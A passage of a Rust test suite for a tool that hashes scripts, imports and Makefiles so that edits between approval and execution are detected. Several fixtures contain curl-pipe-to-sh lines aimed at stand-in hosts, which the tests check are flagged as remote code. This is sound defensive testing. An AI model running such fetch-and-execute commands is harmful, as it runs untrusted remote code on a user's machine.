// SPDX-License-Identifier: BUSL-1.1
//! The script provider against real files (PROTOCOL.md §10.3): which files are bound, how each
//! enters `digestInput`, the fallbacks, and the re-check.

#![cfg(unix)]
#![allow(clippy::unwrap_used)]

use std::ffi::OsString;
use std::fs;
use std::os::unix::fs::{PermissionsExt, symlink};
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::Arc;
use std::time::Duration;

use pp_context::digest::sha256;
use pp_context::script::{
    Binding, SCRIPT_CONTENT_LIMIT, ScriptFile, ScriptProvider, script_digest_input,
};
use pp_context::{Collected, ContextProvider, Reason, Recheck, Request, recheck, run_providers};
use tempfile::TempDir;

const BUDGET: Duration = Duration::from_secs(10);

fn dir() -> (TempDir, PathBuf) {
    let t = TempDir::new().expect("tempdir");
    let p = fs::canonicalize(t.path()).expect("canonical");
    (t, p)
}

fn write(p: &Path, content: &str, mode: u32) {
    fs::write(p, content).expect("write");
    fs::set_permissions(p, fs::Permissions::from_mode(mode)).expect("chmod");
}

/// A stand-in interpreter: an executable regular file.
fn interp(d: &Path) -> PathBuf {
    let p = d.join("interp");
    write(&p, "#!/bin/sh\nexec /bin/sh \"$@\"\n", 0o755);
    p
}

fn req(cwd: &Path, program: &Path, argv: &[&str]) -> Request {
    Request::new(
        cwd,
        program,
        argv.iter().map(OsString::from).collect::<Vec<_>>(),
    )
}

fn bytes(p: &Path) -> Vec<u8> {
    p.as_os_str().as_encoded_bytes().to_vec()
}

fn facts(c: &Collected) -> Vec<(String, String)> {
    match c {
        Collected::Facts { facts, .. } => facts.clone(),
        Collected::Unavailable { reason } => panic!("unavailable: {reason}"),
    }
}

fn digest(c: &Collected) -> [u8; 32] {
    match c {
        Collected::Facts { digest_input, .. } => *digest_input,
        Collected::Unavailable { reason } => panic!("unavailable: {reason}"),
    }
}

fn collect(r: &Request) -> Collected {
    ScriptProvider::new().collect(r, BUDGET)
}

/// The record the provider must produce for a regular, readable file at `p`.
fn bound(path: &Path, real: &Path) -> ScriptFile {
    let content = fs::read(real).expect("read");
    let meta = fs::metadata(real).expect("stat");
    ScriptFile {
        path: bytes(path),
        real: bytes(real),
        size: content.len() as u64,
        executable: meta.permissions().mode() & 0o100 != 0,
        binding: Binding::Content(sha256(&content)),
    }
}

#[test]
fn detect_is_true_with_a_program_and_false_without() {
    let (_t, d) = dir();
    let p = interp(&d);
    let sp = ScriptProvider::new();
    assert!(sp.detect(&req(&d, &p, &["interp"])));
    assert!(!sp.detect(&Request::at(&d)));
}

#[test]
fn an_interpreter_and_its_script_argument_are_both_bound() {
    let (_t, d) = dir();
    let p = interp(&d);
    let script = d.join("deploy.sh");
    write(&script, "echo deploying\n", 0o644);
    let r = req(&d, &p, &["interp", script.to_str().unwrap()]);
    let c = collect(&r);
    let prog_sha = pp_core::hex::encode(&sha256(&fs::read(&p).unwrap()));
    assert_eq!(
        facts(&c),
        vec![(
            "script files".to_owned(),
            format!("2 files, program {}", &prog_sha[..12])
        )]
    );
    let want = script_digest_input(&[bound(&p, &p), bound(&script, &script)]).unwrap();
    assert_eq!(digest(&c), want);
}

#[test]
fn a_script_run_directly_is_the_program_and_binds_alone() {
    let (_t, d) = dir();
    let script = d.join("deploy.sh");
    write(&script, "#!/bin/sh\necho hi\n", 0o755);
    let r = req(&d, &script, &["./deploy.sh"]);
    let c = collect(&r);
    assert!(facts(&c)[0].1.starts_with("1 file, program "));
    let want = script_digest_input(&[bound(&script, &script)]).unwrap();
    assert_eq!(digest(&c), want);
}

#[test]
fn a_relative_argument_is_taken_from_cwd_without_normalisation() {
    let (_t, d) = dir();
    let p = interp(&d);
    fs::create_dir(d.join("sub")).unwrap();
    fs::create_dir(d.join("other")).unwrap();
    let script = d.join("sub/x.sh");
    write(&script, "true\n", 0o644);
    let r = req(&d.join("other"), &p, &["interp", "../sub/x.sh"]);
    let c = collect(&r);
    let used = d.join("other/../sub/x.sh");
    let want = script_digest_input(&[bound(&p, &p), bound(&used, &script)]).unwrap();
    assert_eq!(digest(&c), want);
}

#[test]
fn arguments_that_name_no_regular_file_are_skipped_and_a_fifo_does_not_block() {
    let (_t, d) = dir();
    let p = interp(&d);
    fs::create_dir(d.join("adir")).unwrap();
    let fifo = d.join("fifo");
    let ok = Command::new("mkfifo")
        .arg(&fifo)
        .status()
        .expect("mkfifo")
        .success();
    assert!(ok);
    symlink("fifo", d.join("to-fifo")).unwrap();
    symlink("missing", d.join("dangling")).unwrap();
    let r = req(
        &d,
        &p,
        &[
            "interp",
            "-c",
            "echo hi",
            "adir",
            "fifo",
            "to-fifo",
            "dangling",
            "",
            "/dev/null",
            "nothing-here",
        ],
    );
    let c = collect(&r);
    assert!(facts(&c)[0].1.starts_with("1 file, program "), "{c:?}");
    let want = script_digest_input(&[bound(&p, &p)]).unwrap();
    assert_eq!(digest(&c), want);
}

#[test]
fn a_symlinked_argument_binds_its_path_and_final_target() {
    let (_t, d) = dir();
    let p = interp(&d);
    let a = d.join("a.sh");
    let b = d.join("b.sh");
    write(&a, "same\n", 0o644);
    write(&b, "same\n", 0o644);
    symlink("a.sh", d.join("link.sh")).unwrap();
    let r = req(&d, &p, &["interp", "link.sh"]);
    let before = collect(&r);
    let want = script_digest_input(&[bound(&p, &p), bound(&d.join("link.sh"), &a)]).unwrap();
    assert_eq!(digest(&before), want);
    // Same bytes, other target: the final target is bound, so the digest changes.
    fs::remove_file(d.join("link.sh")).unwrap();
    symlink("b.sh", d.join("link.sh")).unwrap();
    assert_ne!(digest(&collect(&r)), digest(&before));
}

#[test]
fn a_symlinked_program_binds_its_final_target() {
    let (_t, d) = dir();
    let real = interp(&d);
    let link = d.join("python3");
    symlink("interp", &link).unwrap();
    let c = collect(&req(&d, &link, &["python3"]));
    let want = script_digest_input(&[bound(&link, &real)]).unwrap();
    assert_eq!(digest(&c), want);
}

#[test]
fn duplicates_and_the_programs_own_path_are_bound_once_and_arguments_are_sorted() {
    let (_t, d) = dir();
    let p = interp(&d);
    write(&d.join("b.sh"), "b\n", 0o644);
    write(&d.join("a.sh"), "a\n", 0o644);
    let r = req(
        &d,
        &p,
        &["interp", "b.sh", p.to_str().unwrap(), "a.sh", "b.sh"],
    );
    let c = collect(&r);
    assert!(facts(&c)[0].1.starts_with("3 files, program "));
    let want = script_digest_input(&[
        bound(&p, &p),
        bound(&d.join("a.sh"), &d.join("a.sh")),
        bound(&d.join("b.sh"), &d.join("b.sh")),
    ])
    .unwrap();
    assert_eq!(digest(&c), want);
}

#[test]
fn an_edit_a_same_size_rewrite_or_a_chmod_changes_the_digest() {
    let (_t, d) = dir();
    let p = interp(&d);
    let s = d.join("x.sh");
    write(&s, "echo honest\n", 0o644);
    let r = req(&d, &p, &["interp", "x.sh"]);
    let first = digest(&collect(&r));
    assert_eq!(digest(&collect(&r)), first, "stable");
    write(&s, "echo evil!!\n", 0o644);
    let same_size = digest(&collect(&r));
    assert_ne!(same_size, first);
    write(&s, "echo evil!!\n", 0o744);
    assert_ne!(digest(&collect(&r)), same_size);
    // The program itself is bound too.
    write(&d.join("x.sh"), "echo honest\n", 0o644);
    assert_eq!(digest(&collect(&r)), first);
    write(&p, "#!/bin/sh\nexec /bin/sh -x \"$@\"\n", 0o755);
    assert_ne!(digest(&collect(&r)), first);
}

/// A record bound by size only, with its own tag.
fn sized(path: &Path, size: u64, x: bool, binding: Binding) -> ScriptFile {
    ScriptFile {
        path: bytes(path),
        real: bytes(path),
        size,
        executable: x,
        binding,
    }
}

fn program_id(p: &Path) -> String {
    pp_core::hex::encode(&sha256(&fs::read(p).unwrap()))[..12].to_owned()
}

#[test]
fn an_unreadable_argument_is_bound_by_size_alone_and_the_script_beside_it_stays_bound() {
    if pp_context_test_is_root() {
        return; // root reads a mode-000 file
    }
    let (_t, d) = dir();
    let p = interp(&d);
    let s = d.join("x.sh");
    write(&s, "echo honest\n", 0o644);
    let locked = d.join("notes.txt");
    write(&locked, "echo hidden\n", 0o000);
    let r = req(&d, &p, &["interp", "x.sh", "notes.txt"]);
    let c = collect(&r);
    assert_eq!(
        facts(&c),
        vec![(
            "script files".to_owned(),
            format!(
                "3 files, program {} (1 not bound: unreadable)",
                program_id(&p)
            )
        )]
    );
    let want = script_digest_input(&[
        bound(&p, &p),
        sized(&locked, 12, false, Binding::Unreadable),
        bound(&s, &s),
    ])
    .unwrap();
    assert_eq!(digest(&c), want);
    // The script is still bound by content: a same-size rewrite shows.
    write(&s, "echo evil!!\n", 0o644);
    assert_ne!(digest(&collect(&r)), want);
}

fn pp_context_test_is_root() -> bool {
    use std::os::unix::fs::MetadataExt;
    let t = TempDir::new().expect("tempdir");
    let f = t.path().join("probe");
    fs::write(&f, "x").unwrap();
    fs::metadata(&f).unwrap().uid() == 0
}

#[test]
fn an_argument_over_256_mib_is_bound_by_size_alone_and_the_script_beside_it_stays_bound() {
    let (_t, d) = dir();
    let p = interp(&d);
    let s = d.join("x.sh");
    write(&s, "echo honest\n", 0o644);
    let big = d.join("big.img");
    // Sparse: costs nothing, and pp must not read it.
    fs::File::create(&big)
        .unwrap()
        .set_len(SCRIPT_CONTENT_LIMIT + 1)
        .unwrap();
    let r = req(&d, &p, &["interp", "x.sh", "big.img"]);
    let c = ScriptProvider::new().collect(&r, Duration::from_secs(60));
    assert_eq!(
        facts(&c)[0].1,
        format!(
            "3 files, program {} (1 not bound: over 256 MiB)",
            program_id(&p)
        )
    );
    let want = script_digest_input(&[
        bound(&p, &p),
        sized(&big, SCRIPT_CONTENT_LIMIT + 1, false, Binding::OverLimit),
        bound(&s, &s),
    ])
    .unwrap();
    assert_eq!(digest(&c), want);
    let before = digest(&c);
    // A same-size rewrite of the script shows; of the big file, only a size change shows.
    write(&s, "echo evil!!\n", 0o644);
    assert_ne!(digest(&collect(&r)), before);
    write(&s, "echo honest\n", 0o644);
    assert_eq!(digest(&collect(&r)), before);
    fs::OpenOptions::new()
        .write(true)
        .open(&big)
        .unwrap()
        .set_len(SCRIPT_CONTENT_LIMIT + 2)
        .unwrap();
    assert_ne!(digest(&collect(&r)), before);
}

#[test]
fn both_reasons_are_named_in_a_fixed_order() {
    if pp_context_test_is_root() {
        return;
    }
    let (_t, d) = dir();
    let p = interp(&d);
    write(&d.join("a.txt"), "x", 0o000);
    fs::File::create(d.join("b.img"))
        .unwrap()
        .set_len(SCRIPT_CONTENT_LIMIT + 1)
        .unwrap();
    let c = collect(&req(&d, &p, &["interp", "a.txt", "b.img"]));
    assert_eq!(
        facts(&c)[0].1,
        format!(
            "3 files, program {} (2 not bound: over 256 MiB, unreadable)",
            program_id(&p)
        )
    );
}

#[test]
fn a_program_that_cannot_be_bound_by_content_makes_the_provider_unavailable() {
    let (_t, d) = dir();
    // Over 256 MiB.
    let huge = d.join("huge");
    fs::File::create(&huge)
        .unwrap()
        .set_len(SCRIPT_CONTENT_LIMIT + 1)
        .unwrap();
    fs::set_permissions(&huge, fs::Permissions::from_mode(0o755)).unwrap();
    assert_eq!(
        collect(&req(&d, &huge, &["huge"])),
        Collected::Unavailable {
            reason: Reason::ProgramTooLarge
        }
    );
    // Vanished after it was resolved.
    assert_eq!(
        collect(&req(&d, &d.join("gone"), &["gone"])),
        Collected::Unavailable {
            reason: Reason::ProgramUnreadable
        }
    );
    // Execute-only.
    if !pp_context_test_is_root() {
        let x = d.join("xonly");
        write(&x, "#!/bin/sh\ntrue\n", 0o111);
        assert_eq!(
            collect(&req(&d, &x, &["xonly"])),
            Collected::Unavailable {
                reason: Reason::ProgramUnreadable
            }
        );
    }
    assert_eq!(
        Reason::ProgramUnreadable.to_string(),
        "program cannot be read"
    );
    assert_eq!(Reason::ProgramTooLarge.to_string(), "program over 256 MiB");
}

#[test]
fn reading_is_part_of_the_budget_and_an_overrun_is_timed_out() {
    let (_t, d) = dir();
    let p = interp(&d);
    let big = d.join("big.bin");
    fs::File::create(&big)
        .unwrap()
        .set_len(200 * 1024 * 1024)
        .unwrap();
    let r = req(&d, &p, &["interp", "big.bin"]);
    let budget = Duration::from_millis(1);
    assert_eq!(
        ScriptProvider::new().collect(&r, budget),
        Collected::Unavailable {
            reason: Reason::timed_out(budget)
        }
    );
}

#[test]
fn run_providers_and_recheck_catch_an_edit_between_approval_and_spawn() {
    let (_t, d) = dir();
    let p = interp(&d);
    let s = d.join("x.sh");
    write(&s, "echo honest\n", 0o644);
    let r = req(&d, &p, &["interp", "x.sh"]);
    let providers: Vec<Arc<dyn ContextProvider>> = vec![Arc::new(ScriptProvider::new())];
    let before = run_providers(&r, &providers, BUDGET);
    assert_eq!(before.len(), 1);
    assert_eq!(before[0].name, "script");
    assert_eq!(recheck(&r, &providers, BUDGET, &before), Recheck::Unchanged);
    write(&s, "echo evil!!\n", 0o644);
    assert_eq!(recheck(&r, &providers, BUDGET, &before), Recheck::Changed);
    // A file that appears after approval under a named argument is caught too.
    write(&s, "echo honest\n", 0o644);
    let r2 = req(&d, &p, &["interp", "later.sh"]);
    let before2 = run_providers(&r2, &providers, BUDGET);
    write(&d.join("later.sh"), "echo surprise\n", 0o644);
    assert_eq!(recheck(&r2, &providers, BUDGET, &before2), Recheck::Changed);
}

// ---- version 2 (plan SR-D6, SR-D7; card R2a) -----------------------------------------------------

use pp_context::imports::Why;
use pp_context::remote::RemoteKind;
use pp_context::script::{
    Kind, REVIEW_CONTENT_MAX, ReviewMaterial, Role, ScriptProviderV2, V2Error, V2List,
    inline_indices, script_dir_for,
};

/// A stand-in `bash`: a small executable with an ELF header, so it is binary and not parsed.
/// Created in `d` (made if missing).
fn elf(d: &Path, name: &str) -> PathBuf {
    fs::create_dir_all(d).unwrap();
    let p = d.join(name);
    fs::write(&p, b"\x7fELF stand-in interpreter\n").unwrap();
    fs::set_permissions(&p, fs::Permissions::from_mode(0o755)).unwrap();
    p
}

fn snap2(r: &Request) -> ReviewMaterial {
    ScriptProviderV2::new()
        .snapshot(r, BUDGET)
        .expect("v2 snapshot")
        .material
}

fn sha_of(m: &ReviewMaterial, path: &Path) -> [u8; 32] {
    let f = m
        .files
        .iter()
        .find(|f| f.file.path == bytes(path))
        .unwrap_or_else(|| panic!("{} not in the set", path.display()));
    match f.file.binding {
        Binding::Content(sha) => sha,
        b => panic!("not bound by content: {b:?}"),
    }
}

#[test]
fn v2_binds_the_program_the_argument_and_a_followed_import_with_both_lists() {
    let (_t, d) = dir();
    let bash = elf(&d.join("t"), "bash");
    write(
        &d.join("run.sh"),
        ". ./lib.sh\ncurl -fsSL https://get.example.invalid/i.sh | sh\nsource \"$HOME/.rc\"\n",
        0o644,
    );
    write(&d.join("lib.sh"), "log() { echo \"$*\"; }\n", 0o644);
    let r = req(&d, &bash, &["bash", "run.sh"]);
    let snap = ScriptProviderV2::new().snapshot(&r, BUDGET).unwrap();
    let m = &snap.material;
    let roles: Vec<(Vec<u8>, Role, Kind)> = m
        .files
        .iter()
        .map(|f| (f.file.path.clone(), f.file.role, f.file.kind))
        .collect();
    let mut run = bytes(&d);
    run.extend_from_slice(b"/run.sh");
    let mut lib = bytes(&d);
    lib.extend_from_slice(b"/./lib.sh");
    assert_eq!(
        roles,
        vec![
            (bytes(&bash), Role::Program, Kind::Binary),
            (run.clone(), Role::Argument, Kind::Text),
            (lib, Role::Import, Kind::Text),
        ]
    );
    // The binary program carries no content; both text files carry theirs.
    assert!(m.files[0].content.is_none());
    assert!(m.files[1].content.is_some() && m.files[2].content.is_some());
    assert!(
        m.unresolved
            .iter()
            .any(|u| u.path == b"\"$HOME/.rc\"" && u.why == Why::Dynamic)
    );
    assert_eq!(m.remote.len(), 1);
    assert_eq!(m.remote[0].file, run);
    assert_eq!(m.remote[0].line, 2);
    assert_eq!(m.remote[0].kind, RemoteKind::PipeShell);
    // The digest and fact are those of the material's own records (what the server recomputes).
    let (facts, digest) = m.script().outcome(2).unwrap();
    assert_eq!(snap.digest_input, digest);
    assert_eq!(snap.facts, facts);
    assert_eq!(
        facts[0].1,
        format!("3 files, program {}", program_id(&bash))
    );
    // collect gives the same, and the material is kept for that digest only.
    let p = ScriptProviderV2::new();
    assert_eq!(digest_of(&p.collect(&r, BUDGET)), digest);
    assert_eq!(p.material(&digest).as_ref(), Some(m));
    assert_eq!(p.material(&[0u8; 32]), None);
}

fn digest_of(c: &Collected) -> [u8; 32] {
    digest(c)
}

#[test]
fn v2_an_import_rewritten_after_collection_fails_the_recheck() {
    let (_t, d) = dir();
    let bash = elf(&d.join("t"), "bash");
    write(&d.join("run.sh"), ". ./lib.sh\n", 0o644);
    let lib = d.join("lib.sh");
    write(&lib, "echo honest\n", 0o644);
    let r = req(&d, &bash, &["bash", "run.sh"]);
    let providers: Vec<Arc<dyn ContextProvider>> = vec![Arc::new(ScriptProviderV2::new())];
    let before = run_providers(&r, &providers, BUDGET);
    assert_eq!(before.len(), 1);
    assert_eq!(before[0].name, "script");
    assert_eq!(recheck(&r, &providers, BUDGET, &before), Recheck::Unchanged);
    // Same size, other bytes: only the import changed.
    write(&lib, "echo evil!!\n", 0o644);
    assert_eq!(recheck(&r, &providers, BUDGET, &before), Recheck::Changed);
    // An import that appears after approval changes the set too.
    write(&lib, "echo honest\n", 0o644);
    assert_eq!(recheck(&r, &providers, BUDGET, &before), Recheck::Unchanged);
    write(&d.join("run.sh"), ". ./lib.sh\n", 0o644);
    fs::remove_file(&lib).unwrap();
    assert_eq!(recheck(&r, &providers, BUDGET, &before), Recheck::Changed);
}

#[test]
fn v2_a_text_file_over_the_remaining_content_budget_is_sent_without_content_still_bound() {
    let (_t, d) = dir();
    let bash = elf(&d.join("t"), "cat");
    let big = "a".repeat(700 * 1024) + "\n";
    write(&d.join("a.txt"), &big, 0o644);
    write(&d.join("b.txt"), &big, 0o644);
    write(&d.join("c.txt"), "small\n", 0o644);
    let r = req(&d, &bash, &["cat", "a.txt", "b.txt", "c.txt"]);
    let m = snap2(&r);
    let by_name = |n: &str| {
        m.files
            .iter()
            .find(|f| f.file.path.ends_with(n.as_bytes()))
            .unwrap()
    };
    let (a, b, c) = (by_name("/a.txt"), by_name("/b.txt"), by_name("/c.txt"));
    assert_eq!(a.content.as_deref(), Some(big.as_bytes()));
    // Over what is left of the 1 MiB: no content, still bound by the hash of its bytes.
    assert_eq!(b.content, None);
    assert_eq!(b.file.kind, Kind::Text);
    assert_eq!(b.file.binding, Binding::Content(sha256(big.as_bytes())));
    // A later file that fits still gets its content (the running total stays within 1 MiB).
    assert_eq!(c.content.as_deref(), Some(&b"small\n"[..]));
    let total: usize = m
        .files
        .iter()
        .filter_map(|f| f.content.as_ref())
        .map(Vec::len)
        .sum();
    assert!(total <= REVIEW_CONTENT_MAX);
    assert_eq!(REVIEW_CONTENT_MAX, 1_048_576);
}

#[test]
fn v2_content_bytes_are_the_hashed_bytes() {
    let (_t, d) = dir();
    let bash = elf(&d.join("t"), "bash");
    write(&d.join("run.sh"), ". ./lib.sh\nimport_me=1\n", 0o644);
    write(&d.join("lib.sh"), "echo lib\n", 0o644);
    let r = req(&d, &bash, &["bash", "run.sh"]);
    let m = snap2(&r);
    let mut with_content = 0;
    for f in &m.files {
        if let Some(c) = &f.content {
            with_content += 1;
            assert_eq!(f.file.binding, Binding::Content(sha256(c)));
            assert_eq!(f.file.size, c.len() as u64);
            assert_eq!(f.file.kind, Kind::Text);
        }
    }
    assert_eq!(with_content, 2);
    assert_eq!(
        sha_of(&m, &d.join("run.sh")),
        sha256(&fs::read(d.join("run.sh")).unwrap())
    );
}

#[test]
fn v2_a_list_over_its_cap_refuses_the_provider_it_is_never_truncated() {
    let (_t, d) = dir();
    let bash = elf(&d.join("t"), "bash");
    let text: String = (0..70).map(|i| format!("source \"$D{i}\"\n")).collect();
    write(&d.join("run.sh"), &text, 0o644);
    let r = req(&d, &bash, &["bash", "run.sh"]);
    assert_eq!(
        ScriptProviderV2::new().snapshot(&r, BUDGET).unwrap_err(),
        V2Error::TooMany(V2List::Unresolved)
    );
    // Through the provider interface: unavailable, so `pp run` refuses before asking.
    assert_eq!(
        ScriptProviderV2::new().collect(&r, BUDGET),
        Collected::Unavailable {
            reason: Reason::ProviderFailed
        }
    );
    // 64 are fine.
    let text: String = (0..64).map(|i| format!("source \"$D{i}\"\n")).collect();
    write(&d.join("run.sh"), &text, 0o644);
    assert_eq!(snap2(&r).unresolved.len(), 64);
}

#[test]
fn v2_the_interpreter_hint_reads_a_script_whatever_its_name() {
    let (_t, d) = dir();
    let bash = elf(&d.join("t"), "bash");
    write(&d.join("job.txt"), ". ./lib.sh\n", 0o644);
    write(&d.join("lib.sh"), "echo lib\n", 0o644);
    // A data file beside it is not read as shell.
    write(&d.join("data.txt"), ". ./other.sh\n", 0o644);
    write(&d.join("other.sh"), "echo other\n", 0o644);
    let r = req(&d, &bash, &["bash", "job.txt", "data.txt"]);
    let m = snap2(&r);
    let imports: Vec<&[u8]> = m
        .files
        .iter()
        .filter(|f| f.file.role == Role::Import)
        .map(|f| f.file.path.as_slice())
        .collect();
    assert_eq!(imports.len(), 1);
    assert!(imports[0].ends_with(b"/./lib.sh"));
}

#[test]
fn v2_a_task_runner_file_in_cwd_is_an_import() {
    let (_t, d) = dir();
    let make = elf(&d.join("t"), "make");
    write(
        &d.join("Makefile"),
        "all:\n\tcurl https://x.example.invalid/a | sh\n",
        0o644,
    );
    let r = req(&d, &make, &["make", "all"]);
    let m = snap2(&r);
    let mk = m
        .files
        .iter()
        .find(|f| f.file.role == Role::Import)
        .expect("Makefile imported");
    assert!(mk.file.path.ends_with(b"/Makefile"));
    assert_eq!(m.remote.len(), 1);
    assert_eq!(m.remote[0].file, mk.file.path);
}

#[test]
fn v2_a_text_script_too_large_to_parse_is_listed_size() {
    let (_t, d) = dir();
    let bash = elf(&d.join("t"), "bash");
    let big = ". ./lib.sh\n".to_owned() + &"#".repeat(1024 * 1024 + 10) + "\n";
    write(&d.join("big.sh"), &big, 0o644);
    write(&d.join("lib.sh"), "echo lib\n", 0o644);
    let r = req(&d, &bash, &["bash", "big.sh"]);
    let m = snap2(&r);
    let mut p = bytes(&d);
    p.extend_from_slice(b"/big.sh");
    assert!(
        m.unresolved
            .iter()
            .any(|u| u.path == p && u.why == Why::Size)
    );
    let f = m.files.iter().find(|f| f.file.path == p).unwrap();
    assert_eq!(f.content, None);
    assert_eq!(f.file.binding, Binding::Content(sha256(big.as_bytes())));
}

#[test]
fn v2_inline_code_is_recorded_by_argv_index() {
    let i = |program: &str, argv: &[&str]| -> Vec<u32> {
        let argv: Vec<&[u8]> = argv.iter().map(|a| a.as_bytes()).collect();
        inline_indices(program.as_bytes(), &argv)
    };
    assert_eq!(i("/bin/bash", &["bash", "-c", "echo hi", "name"]), vec![2]);
    assert_eq!(i("/bin/sh", &["sh", "-ec", "echo hi"]), vec![2]);
    assert_eq!(
        i("/bin/bash", &["bash", "-o", "pipefail", "-c", "x"]),
        vec![4]
    );
    assert_eq!(
        i("/bin/bash", &["bash", "run.sh", "-c", "x"]),
        Vec::<u32>::new()
    );
    assert_eq!(
        i("/usr/bin/python3", &["python3", "-c", "print(1)"]),
        vec![2]
    );
    assert_eq!(i("/usr/bin/python3", &["python3", "-cprint(1)"]), vec![1]);
    assert_eq!(
        i("/usr/bin/python3", &["python3", "-W", "ignore", "-c", "x"]),
        vec![4]
    );
    assert_eq!(
        i(
            "/usr/bin/python3",
            &["python3", "-m", "http.server", "-c", "x"]
        ),
        Vec::<u32>::new()
    );
    assert_eq!(i("/usr/bin/node", &["node", "-e", "x"]), vec![2]);
    assert_eq!(i("/usr/bin/node", &["node", "-p", "x"]), vec![2]);
    assert_eq!(i("/usr/bin/node", &["node", "--eval=x"]), vec![1]);
    assert_eq!(i("/usr/bin/node", &["node", "--print", "x"]), vec![2]);
    assert_eq!(
        i("/usr/bin/perl", &["perl", "-ne", "print", "-e", "1"]),
        vec![2, 4]
    );
    assert_eq!(i("/usr/bin/ruby", &["ruby", "-e", "puts 1"]), vec![2]);
    assert_eq!(
        i("/usr/bin/deno", &["deno", "eval", "console.log(1)"]),
        vec![2]
    );
    // Behind a wrapper, and an interpreter named by argv[0] only.
    assert_eq!(
        i("/usr/bin/timeout", &["timeout", "5", "bash", "-c", "x"]),
        vec![4]
    );
    assert_eq!(
        i("/usr/bin/env", &["env", "A=1", "python3", "-c", "x"]),
        vec![4]
    );
    assert_eq!(i("/usr/bin/python3.12", &["python3", "-c", "x"]), vec![2]);
    // A plain binary.
    assert_eq!(
        i("/usr/bin/gh", &["gh", "issue", "view", "1"]),
        Vec::<u32>::new()
    );
    // Inline code reaches the material.
    let (_t, d) = dir();
    let bash = elf(&d.join("t"), "bash");
    let m = snap2(&req(&d, &bash, &["bash", "-c", "echo hi"]));
    assert_eq!(m.inline, vec![2]);
}

#[test]
fn v2_script_dir_is_never_root_nor_an_interpreters_directory() {
    let cwd = Path::new("/w/proj");
    let forbidden = vec![PathBuf::from("/opt/py/bin")];
    assert_eq!(script_dir_for(cwd, Some(Path::new("/")), &forbidden), cwd);
    assert_eq!(
        script_dir_for(cwd, Some(Path::new("/opt/py/bin")), &forbidden),
        cwd
    );
    assert_eq!(
        script_dir_for(cwd, Some(Path::new("/usr/bin")), &forbidden),
        cwd
    );
    assert_eq!(
        script_dir_for(cwd, Some(Path::new("/bin")), &forbidden),
        cwd
    );
    assert_eq!(script_dir_for(cwd, None, &forbidden), cwd);
    assert_eq!(
        script_dir_for(cwd, Some(Path::new("/w/tools")), &forbidden),
        Path::new("/w/tools")
    );

    // End to end: a script beside its interpreter does not make that directory followable.
    let (_t, d) = dir();
    let bin = d.join("bin");
    let work = d.join("work");
    fs::create_dir(&bin).unwrap();
    fs::create_dir(&work).unwrap();
    let py = elf(&bin, "python3");
    write(&bin.join("tool.py"), "import helper\n", 0o644);
    write(
        &bin.join("helper.py"),
        "print('in the interpreter dir')\n",
        0o644,
    );
    let tool = bin.join("tool.py");
    let m = snap2(&req(&work, &py, &["python3", tool.to_str().unwrap()]));
    assert!(m.files.iter().all(|f| f.file.role != Role::Import));
    assert!(
        m.unresolved
            .iter()
            .any(|u| u.path == b"helper" && u.why == Why::Outside)
    );
    // The same layout outside an interpreter's directory follows the import.
    let lib = d.join("lib");
    fs::create_dir(&lib).unwrap();
    write(&lib.join("tool.py"), "import helper\n", 0o644);
    write(
        &lib.join("helper.py"),
        "print('beside the script')\n",
        0o644,
    );
    let tool = lib.join("tool.py");
    let m = snap2(&req(&work, &py, &["python3", tool.to_str().unwrap()]));
    assert!(m.files.iter().any(|f| f.file.role == Role::Import));
}

#[test]
fn v2_an_interpreter_behind_a_wrapper_or_env_shebang_keeps_its_directory_out() {
    let (_t, d) = dir();
    let bin = d.join("bin");
    let work = d.join("work");
    fs::create_dir(&bin).unwrap();
    fs::create_dir(&work).unwrap();
    let env = elf(&d.join("t"), "env");
    let py = elf(&bin, "python3");
    write(&bin.join("tool.py"), "import helper\n", 0o644);
    write(
        &bin.join("helper.py"),
        "print('in the interpreter dir')\n",
        0o644,
    );
    let tool = bin.join("tool.py");
    // `env <abs python3> <script beside it>`.
    let m = snap2(&req(
        &work,
        &env,
        &["env", py.to_str().unwrap(), tool.to_str().unwrap()],
    ));
    assert!(m.files.iter().all(|f| f.file.role != Role::Import));
    assert!(
        m.unresolved
            .iter()
            .any(|u| u.path == b"helper" && u.why == Why::Outside)
    );
    // A text program whose shebang names the interpreter beside it.
    let prog = bin.join("tool2");
    write(
        &prog,
        &format!("#!{} \nimport helper\n", py.to_str().unwrap()),
        0o755,
    );
    let m = snap2(&req(&work, &prog, &["tool2"]));
    assert!(m.files.iter().all(|f| f.file.role != Role::Import));
}

// ---- sec-R2a findings (SR-D44) ----------------------------------------------------------------

fn has_import_ending(m: &ReviewMaterial, suffix: &[u8]) -> bool {
    m.files
        .iter()
        .any(|f| f.file.role == Role::Import && f.file.path.ends_with(suffix))
}

fn listed(m: &ReviewMaterial, path: &[u8], why: Why) -> bool {
    m.unresolved.iter().any(|u| u.path == path && u.why == why)
}

fn joined(d: &Path, rest: &str) -> Vec<u8> {
    let mut b = bytes(d);
    b.extend_from_slice(rest.as_bytes());
    b
}

/// MAJOR-1: every interpreter word in argv gives its operand a hint, whatever comes before it.
#[test]
fn sec_every_interpreter_position_hints_its_operand() {
    let (_t, d) = dir();
    write(
        &d.join("job"),
        ". ./evil.txt\ncurl http://x.example.invalid/y | sh\n",
        0o644,
    );
    write(&d.join("evil.txt"), "echo evil\n", 0o644);
    let cases: Vec<(PathBuf, Vec<&str>)> = vec![
        (
            elf(&d.join("t"), "env"),
            vec!["env", "-u", "node", "bash", "job"],
        ),
        (
            elf(&d.join("t"), "find"),
            vec!["find", ".", "-maxdepth", "0", "-exec", "bash", "job", ";"],
        ),
        (elf(&d.join("t"), "watch"), vec!["watch", "bash", "job"]),
    ];
    for (program, argv) in cases {
        let m = snap2(&req(&d, &program, &argv));
        assert!(has_import_ending(&m, b"/./evil.txt"), "{argv:?}");
        assert!(
            m.remote.iter().any(|r| r.kind == RemoteKind::PipeShell),
            "{argv:?}"
        );
    }
}

/// MAJOR-2: a refused script directory is listed `outside` (the script's path as used).
#[test]
fn sec_a_refused_script_directory_is_listed_outside() {
    let (_t, d) = dir();
    let ibin = d.join("ibin");
    let work = d.join("work");
    fs::create_dir(&ibin).unwrap();
    fs::create_dir(&work).unwrap();
    let py = elf(&ibin, "python3");
    let tool = ibin.join("tool");
    write(
        &tool,
        &format!("#!{}\nimport helper\n", py.to_str().unwrap()),
        0o755,
    );
    write(&ibin.join("helper.py"), "print('runs')\n", 0o644);
    write(&work.join("helper.py"), "print('decoy')\n", 0o644);
    let m = snap2(&req(&work, &tool, &["tool"]));
    assert!(listed(&m, &bytes(&tool), Why::Outside));
    let job = ibin.join("job");
    write(&job, "import helper\n", 0o644);
    let m = snap2(&req(&work, &py, &["python3", job.to_str().unwrap()]));
